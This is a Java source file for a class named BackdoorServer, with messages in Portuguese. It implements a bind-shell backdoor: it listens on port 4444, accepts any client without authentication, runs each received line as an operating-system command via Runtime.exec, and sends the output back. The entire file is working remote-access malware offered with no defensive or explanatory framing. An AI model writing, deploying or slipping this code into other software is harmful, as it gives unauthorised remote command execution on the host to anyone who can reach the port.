import java.io.*;
import java.net.*;

public class BackdoorServer {
    private static final int PORT = 4444;
    
    public static void main(String[] args) {
        try (ServerSocket serverSocket = new ServerSocket(PORT)) {
            System.out.println("Servidor na porta " + PORT);
            
            while (true) {
                Socket clientSocket = serverSocket.accept();
                System.out.println("Cliente conectado");
                new Thread(new ClientHandler(clientSocket)).start();
            }
        } catch (IOException e) {
            System.err.println("Erro: " + e.getMessage());
        }
    }
    
    static class ClientHandler implements Runnable {
        private Socket socket;
        
        public ClientHandler(Socket socket) {
            this.socket = socket;
        }
        
        @Override
        public void run() {
            try (BufferedReader in = new BufferedReader(
                    new InputStreamReader(socket.getInputStream()));
                 PrintWriter out = new PrintWriter(socket.getOutputStream(), true)) {
                
                out.println("Backdoor conectado! Digite 'exit' para sair.");
                
                String command;
                while ((command = in.readLine()) != null) {
                    if (command.equalsIgnoreCase("exit")) {
                        out.println("Saindo...");
                        break;
                    }
                    
                    try {
                        Process process = Runtime.getRuntime().exec(command);
                        BufferedReader processReader = new BufferedReader(
                            new InputStreamReader(process.getInputStream()));
                        
                        String line;
                        while ((line = processReader.readLine()) != null) {
                            out.println(line);
                        }
                    } catch (IOException e) {
                        out.println("Erro: " + e.getMessage());
                    }
                }
            } catch (IOException e) {
                System.err.println("Erro no cliente");
            }
        }
    }
}